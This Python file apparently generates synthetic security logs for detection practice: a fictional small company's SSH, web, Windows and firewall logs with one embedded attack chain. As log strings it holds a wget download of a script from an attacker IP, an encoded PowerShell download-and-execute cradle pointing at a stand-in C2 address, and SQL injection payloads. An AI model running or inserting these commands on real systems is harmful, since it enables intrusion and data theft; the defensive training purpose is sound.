"""Attack simulator: writes 24 hours of realistic-looking logs for a tiny company.

The fictional network ("corp.local"):
  web01  10.0.0.5    Ubuntu web server, SSH + Apache exposed to the internet
  dc01   10.0.0.10   Windows domain controller
  ws-01..ws-05  10.0.1.11-15   Windows workstations (Sysmon installed)
  fw01   perimeter firewall logging every outbound connection

Most of the logs are BENIGN noise (normal users, admins, internet background
radiation). Hidden inside is one attack chain, the story the detections
should reconstruct:

  02:10  Recon       185.220.101.47 scans the website with Nikto, then sqlmap
  02:40  Cred access 203.0.113.66 brute-forces SSH on web01 and gets in as 'deploy'
  09:12  Cred access 198.51.100.23 password-sprays the DC, compromises 'jsmith'
  09:20  Execution   jsmith opens a macro doc on ws-03 -> Word spawns encoded PowerShell
  09:21  C2          ws-03 starts beaconing to 192.0.2.150:443 every ~60s
  09:35  Discovery   whoami / net group / nltest burst on ws-03
  10:05  Persistence backdoor admin 'svc_backup2' created on dc01
  10:30  Evasion     Security log cleared on dc01

All IPs used for attackers are from documentation/test ranges or are fictional.
Nothing here is real malware: the "payload" is just a string in a log file.
"""

from __future__ import annotations

import base64
import csv
import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path

USERS = {  # workstation -> primary user
    "ws-01": "mjones", "ws-02": "alee", "ws-03": "jsmith", "ws-04": "kpatel", "ws-05": "admin_tom",
}
WS_IP = {"ws-01": "10.0.1.11", "ws-02": "10.0.1.12", "ws-03": "10.0.1.13",
         "ws-04": "10.0.1.14", "ws-05": "10.0.1.15"}
ALL_DOMAIN_USERS = ["mjones", "alee", "jsmith", "kpatel", "admin_tom", "dnguyen", "rgarcia",
                    "twilson", "schen", "bmartin", "lthomas", "ewhite", "hclark", "pwright",
                    "nlopez", "cyoung", "gking", "fscott"]

C2_IP = "192.0.2.150"
ASSETS = {
    "10.0.0.5": {"hostname": "web01", "role": "Web server (Ubuntu)"},
    "10.0.0.10": {"hostname": "dc01", "role": "Domain controller"},
    "10.0.0.50": {"hostname": "mon01", "role": "Monitoring server"},
    **{ip: {"hostname": ws, "role": "Workstation", "owner": USERS[ws]} for ws, ip in WS_IP.items()},
}

BROWSER_UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
    "Mozilla/5.0 (X11; Linux x86_64; rv:132.0) Gecko/20100101 Firefox/132.0",
]


class Simulator:
    def __init__(self, day: datetime, seed: int = 42, attacks: bool = True):
        self.day = day.replace(hour=0, minute=0, second=0, microsecond=0, tzinfo=timezone.utc)
        self.rng = random.Random(seed)
        self.attacks = attacks
        self.auth: list[tuple[datetime, str]] = []
        self.web: list[tuple[datetime, str]] = []
        self.win: list[tuple[datetime, dict]] = []
        self.conn: list[tuple[datetime, dict]] = []
        self._pid = 1000

    # ------------------------------------------------------------ helpers
    def t(self, h: int, m: int = 0, s: float = 0) -> datetime:
        return self.day + timedelta(hours=h, minutes=m, seconds=s)

    def rand_time(self, start_h: float, end_h: float) -> datetime:
        return self.day + timedelta(seconds=self.rng.uniform(start_h * 3600, end_h * 3600))

    def pid(self) -> int:
        self._pid += self.rng.randint(1, 40)
        return self._pid

    # ------------------------------------------------------------ writers (raw formats)
    def ssh(self, ts, msg):
        self.auth.append((ts, f"{ts:%b} {ts.day:>2} {ts:%H:%M:%S} web01 sshd[{self.pid()}]: {msg}"))

    def sudo(self, ts, user, cmd):
        self.auth.append((ts, f"{ts:%b} {ts.day:>2} {ts:%H:%M:%S} web01 sudo: {user:>8} : "
                              f"TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={cmd}"))

    def http(self, ts, ip, method, url, status, ua, size=None):
        size = size if size is not None else self.rng.randint(200, 15000)
        self.web.append((ts, f'{ip} - - [{ts:%d/%b/%Y:%H:%M:%S} +0000] "{method} {url} HTTP/1.1" '
                             f'{status} {size} "-" "{ua}"'))

    def winevent(self, ts, host, eid, data, channel="Security"):
        self.win.append((ts, {
            "TimeCreated": ts.isoformat().replace("+00:00", "Z"),
            "EventID": eid, "Channel": channel,
            "Computer": f"{host}.corp.local", "EventData": data,
        }))

    def sysmon_proc(self, ts, host, user, image, cmdline, parent):
        self.winevent(ts, host, 1, {
            "Image": image, "CommandLine": cmdline, "ParentImage": parent,
            "User": f"CORP\\{user}", "ProcessId": str(self.pid()),
        }, channel="Microsoft-Windows-Sysmon/Operational")

    def connection(self, ts, src, dst, port, out_b=None, in_b=None):
        self.conn.append((ts, {
            "ts": ts.isoformat(), "sensor": "fw01", "src_ip": src, "src_port": self.rng.randint(49152, 65535),
            "dst_ip": dst, "dst_port": port, "proto": "udp" if port in (53, 123) else "tcp",
            "bytes_out": out_b if out_b is not None else self.rng.randint(300, 4000),
            "bytes_in": in_b if in_b is not None else self.rng.randint(500, 250000),
        }))

    # ------------------------------------------------------------ benign activity
    def benign_linux(self):
        # admins doing normal work over SSH from the internal network
        for user, ip in (("alice", "10.0.0.21"), ("bob", "10.0.0.22")):
            for _ in range(self.rng.randint(2, 4)):
                ts = self.rand_time(8, 18)
                if user == "bob" and self.rng.random() < 0.5:    # Bob fat-fingers his password
                    self.ssh(ts - timedelta(seconds=6), f"Failed password for {user} from {ip} port {self.rng.randint(40000, 60000)} ssh2")
                self.ssh(ts, f"Accepted publickey for {user} from {ip} port {self.rng.randint(40000, 60000)} ssh2")
                self.sudo(ts + timedelta(minutes=2), user,
                          self.rng.choice(["/usr/bin/apt update", "/usr/bin/systemctl restart apache2",
                                           "/usr/bin/tail -n 100 /var/log/apache2/error.log"]))
        # internet background noise: random bots trying a few passwords and giving up
        for _ in range(18):
            ip = f"{self.rng.randint(23, 223)}.{self.rng.randint(0, 255)}.{self.rng.randint(0, 255)}.{self.rng.randint(1, 254)}"
            ts = self.rand_time(0, 24)
            for _ in range(self.rng.randint(1, 4)):
                u = self.rng.choice(["root", "admin", "ubuntu", "test", "pi", "oracle"])
                prefix = "" if u in ("root", "ubuntu") else "invalid user "
                self.ssh(ts, f"Failed password for {prefix}{u} from {ip} port {self.rng.randint(30000, 65000)} ssh2")
                ts += timedelta(seconds=self.rng.uniform(2, 20))

    def benign_web(self):
        pages = ["/", "/", "/about", "/products", "/products/12", "/products/7", "/contact",
                 "/static/css/main.css", "/static/js/app.js", "/static/img/logo.png", "/blog/fall-sale"]
        visitors = [f"{self.rng.randint(24, 210)}.{self.rng.randint(0, 255)}.{self.rng.randint(0, 255)}.{self.rng.randint(1, 254)}"
                    for _ in range(70)]
        for _ in range(1800):
            ts = self.rand_time(0, 24)
            ip = self.rng.choice(visitors)
            if self.rng.random() < 0.03:
                self.http(ts, ip, "GET", self.rng.choice(["/favicon.ico", "/apple-touch-icon.png", "/old-page"]),
                          404, self.rng.choice(BROWSER_UAS), 196)
            elif self.rng.random() < 0.04:
                self.http(ts, ip, "POST", "/login", self.rng.choice([200, 302, 401]), self.rng.choice(BROWSER_UAS))
            else:
                self.http(ts, ip, "GET", self.rng.choice(pages), 200, self.rng.choice(BROWSER_UAS))

    def benign_windows(self):
        for ws, user in USERS.items():
            start = self.rand_time(7.8, 9.2)
            if self.rng.random() < 0.3:   # typo at login
                self.winevent(start - timedelta(seconds=10), "dc01", 4625,
                              {"TargetUserName": user, "IpAddress": WS_IP[ws], "LogonType": "3"})
            self.winevent(start, ws, 4624, {"TargetUserName": user, "IpAddress": "-", "LogonType": "2"})
            self.winevent(start + timedelta(seconds=1), "dc01", 4624,
                          {"TargetUserName": user, "IpAddress": WS_IP[ws], "LogonType": "3"})
            explorer = "C:\\Windows\\explorer.exe"
            apps = [("C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", "chrome.exe"),
                    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE", "OUTLOOK.EXE"),
                    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE", "WINWORD.EXE /n"),
                    ("C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE", "EXCEL.EXE"),
                    ("C:\\Users\\%s\\AppData\\Local\\Microsoft\\Teams\\current\\Teams.exe" % user, "Teams.exe")]
            for _ in range(self.rng.randint(8, 15)):
                img, cmd = self.rng.choice(apps)
                self.sysmon_proc(self.rand_time(8.5, 17.5), ws, user, img, f'"{img}" {cmd.split(" ", 1)[-1] if " " in cmd else ""}'.strip(), explorer)
        # IT admin does legit admin things - should NOT trigger high-severity rules
        ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        for cmd in ["Get-Service | Where-Object Status -eq Running",
                    "Get-ADUser -Filter * -Properties LastLogonDate | Export-Csv C:\\temp\\users.csv",
                    "Restart-Service Spooler"]:
            self.sysmon_proc(self.rand_time(10, 16), "ws-05", "admin_tom", ps, f'"{ps}" -Command "{cmd}"', "C:\\Windows\\explorer.exe")
        self.sysmon_proc(self.rand_time(10, 16), "ws-05", "admin_tom", "C:\\Windows\\System32\\whoami.exe", "whoami", "C:\\Windows\\System32\\cmd.exe")
        # a legit new-hire account (benign true positive for the low-severity rule)
        self.winevent(self.t(14, 2, 11), "dc01", 4720, {"SubjectUserName": "admin_tom", "TargetUserName": "new.hire"})
        self.winevent(self.t(14, 2, 40), "dc01", 4728, {"SubjectUserName": "admin_tom", "TargetUserName": "Domain Users",
                                                         "MemberName": "CN=new.hire,CN=Users,DC=corp,DC=local"})

    def benign_network(self):
        popular = ["142.250.80.46", "151.101.1.69", "13.107.42.14", "52.96.165.2", "104.18.32.7",
                   "172.217.12.110", "140.82.112.3", "23.215.0.136", "20.190.151.68", "162.247.243.29"]
        for ws, ip in WS_IP.items():
            t = self.rand_time(8, 9)
            end = self.t(17, 30)
            while t < end:      # bursty human browsing: clusters of requests, then idle
                for _ in range(self.rng.randint(2, 8)):
                    self.connection(t, ip, self.rng.choice(popular), 443)
                    t += timedelta(seconds=self.rng.expovariate(1 / 4))
                t += timedelta(seconds=self.rng.expovariate(1 / 420))
        # NTP sync from the DC: perfectly periodic but harmless (excluded in MS-014)
        t = self.t(0)
        while t < self.t(24):
            self.connection(t, "10.0.0.10", "162.159.200.123", 123, 76, 76)
            t += timedelta(seconds=64)
        # monitoring agent heartbeat to an internal server (excluded in MS-014)
        t = self.t(0, 0, 13)
        while t < self.t(24):
            self.connection(t, "10.0.0.5", "10.0.0.50", 8220, 900, 300)
            t += timedelta(seconds=60 + self.rng.uniform(-0.5, 0.5))

    # ------------------------------------------------------------ the attack
    def attack_web_recon(self):
        ip, ua = "185.220.101.47", "Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:Port Check)"
        wordlist = ["/admin", "/administrator", "/wp-login.php", "/wp-admin/", "/phpmyadmin/", "/.env", "/.git/config",
                    "/backup.zip", "/config.php.bak", "/server-status", "/cgi-bin/test.cgi", "/login.jsp", "/manager/html",
                    "/console", "/api/v1/users", "/.aws/credentials", "/db.sql", "/web.config", "/test.php", "/info.php",
                    "/shell.php", "/uploads/", "/install.php", "/xmlrpc.php", "/.htaccess", "/robots.txt", "/sitemap.xml"]
        ts = self.t(2, 10, 3)
        for i in range(130):
            path = wordlist[i % len(wordlist)] + ("" if i < len(wordlist) else f"?v={i}")
            status = 200 if path in ("/robots.txt", "/sitemap.xml") else (403 if path == "/server-status" else 404)
            self.http(ts, ip, "GET", path, status, ua, 196 if status == 404 else None)
            ts += timedelta(seconds=self.rng.uniform(0.5, 2.5))
        # then SQL injection with sqlmap against a product page
        ua2 = "sqlmap/1.8.11#stable (https://sqlmap.org)"
        payloads = ["12'", "12%27%20OR%20%271%27=%271", "12%20OR%201=1--", "12%20AND%20SLEEP(5)",
                    "12%20UNION%20ALL%20SELECT%20NULL,NULL,NULL--",
                    "12%20UNION%20SELECT%20table_name,NULL%20FROM%20information_schema.tables--",
                    "12%20UNION%20SELECT%20username,password%20FROM%20users--"]
        ts = self.t(2, 16, 30)
        for i in range(28):
            self.http(ts, ip, "GET", f"/products?id={payloads[i % len(payloads)]}",
                      self.rng.choice([200, 500, 500]), ua2)
            ts += timedelta(seconds=self.rng.uniform(1, 6))

    def attack_ssh_bruteforce(self):
        ip = "203.0.113.66"
        ts = self.t(2, 40, 1)
        users = ["root", "admin", "ubuntu", "test", "oracle", "deploy", "git", "postgres"]
        for i in range(46):
            u = users[i % len(users)]
            prefix = "" if u in ("root", "ubuntu", "deploy") else "invalid user "
            self.ssh(ts, f"Failed password for {prefix}{u} from {ip} port {self.rng.randint(30000, 65000)} ssh2")
            ts += timedelta(seconds=self.rng.uniform(2, 5))
        self.ssh(ts + timedelta(seconds=3), f"Accepted password for deploy from {ip} port 51877 ssh2")
        # post-exploitation: no rule covers this yet (a good exercise: write one!)
        self.sudo(ts + timedelta(minutes=1), "deploy", "/usr/bin/wget http://203.0.113.66/x.sh -O /tmp/.x.sh")
        self.sudo(ts + timedelta(minutes=1, seconds=20), "deploy", "/usr/bin/crontab -l")

    def attack_password_spray(self):
        ip = "198.51.100.23"
        ts = self.t(9, 12, 5)
        targets = [u for u in ALL_DOMAIN_USERS if u != "jsmith"]
        self.rng.shuffle(targets)
        for u in targets:
            self.winevent(ts, "dc01", 4625, {"TargetUserName": u, "IpAddress": ip, "LogonType": "3"})
            ts += timedelta(seconds=self.rng.uniform(5, 12))
        self.winevent(ts + timedelta(seconds=4), "dc01", 4624, {"TargetUserName": "jsmith", "IpAddress": ip, "LogonType": "3"})

    def attack_endpoint(self):
        host, user = "ws-03", "jsmith"
        word = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
        ps = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
        cmd = "C:\\Windows\\System32\\cmd.exe"
        self.sysmon_proc(self.t(9, 20, 2), host, user, word,
                         f'"{word}" /n "C:\\Users\\{user}\\Downloads\\Invoice_Nov.docm"', "C:\\Windows\\explorer.exe")
        # PowerShell -EncodedCommand takes Base64 of UTF-16LE text
        inner = f"IEX (New-Object Net.WebClient).DownloadString('http://{C2_IP}/update')"
        enc = base64.b64encode(inner.encode("utf-16-le")).decode()
        self.sysmon_proc(self.t(9, 20, 41), host, user, ps, f"powershell.exe -nop -w hidden -enc {enc}", word)

        # beaconing every ~60s with small jitter for ~3.5 hours
        t = self.t(9, 21, 5)
        while t < self.t(12, 50):
            self.connection(t, WS_IP[host], C2_IP, 443, self.rng.randint(380, 460), self.rng.randint(150, 260))
            t += timedelta(seconds=60 + self.rng.uniform(-3, 3))

        # discovery burst (cmd.exe spawned by the PowerShell implant)
        t = self.t(9, 35, 10)
        for image, line in [("whoami.exe", "whoami /all"),
                            ("net.exe", 'net group "domain admins" /domain'),
                            ("net.exe", "net user /domain"),
                            ("nltest.exe", "nltest /dclist:corp.local"),
                            ("systeminfo.exe", "systeminfo")]:
            self.sysmon_proc(t, host, user, f"C:\\Windows\\System32\\{image}", line, cmd)
            t += timedelta(seconds=self.rng.uniform(8, 40))

    def attack_persistence(self):
        self.winevent(self.t(10, 5, 12), "dc01", 4720, {"SubjectUserName": "jsmith", "TargetUserName": "svc_backup2"})
        self.winevent(self.t(10, 5, 49), "dc01", 4728, {"SubjectUserName": "jsmith", "TargetUserName": "Domain Admins",
                                                         "MemberName": "CN=svc_backup2,CN=Users,DC=corp,DC=local"})
        self.winevent(self.t(10, 30, 2), "dc01", 1102, {"SubjectUserName": "jsmith"})

    # ------------------------------------------------------------ run
    def run(self, out_dir: Path) -> dict:
        self.benign_linux()
        self.benign_web()
        self.benign_windows()
        self.benign_network()
        if self.attacks:
            self.attack_web_recon()
            self.attack_ssh_bruteforce()
            self.attack_password_spray()
            self.attack_endpoint()
            self.attack_persistence()

        out_dir.mkdir(parents=True, exist_ok=True)
        key = lambda x: x[0]
        with open(out_dir / "auth.log", "w") as f:
            f.writelines(line + "\n" for _, line in sorted(self.auth, key=key))
        with open(out_dir / "access.log", "w") as f:
            f.writelines(line + "\n" for _, line in sorted(self.web, key=key))
        with open(out_dir / "windows.jsonl", "w") as f:
            f.writelines(json.dumps(rec) + "\n" for _, rec in sorted(self.win, key=key))
        with open(out_dir / "conn.csv", "w", newline="") as f:
            rows = [r for _, r in sorted(self.conn, key=key)]
            w = csv.DictWriter(f, fieldnames=list(rows[0].keys()))
            w.writeheader()
            w.writerows(rows)
        with open(out_dir / "assets.json", "w") as f:
            json.dump(ASSETS, f, indent=2)
        return {"auth.log": len(self.auth), "access.log": len(self.web),
                "windows.jsonl": len(self.win), "conn.csv": len(self.conn)}


def generate(out_dir: Path, day: datetime | None = None, seed: int = 42, attacks: bool = True) -> dict:
    day = day or (datetime.now(timezone.utc) - timedelta(days=1))
    return Simulator(day, seed, attacks).run(Path(out_dir))
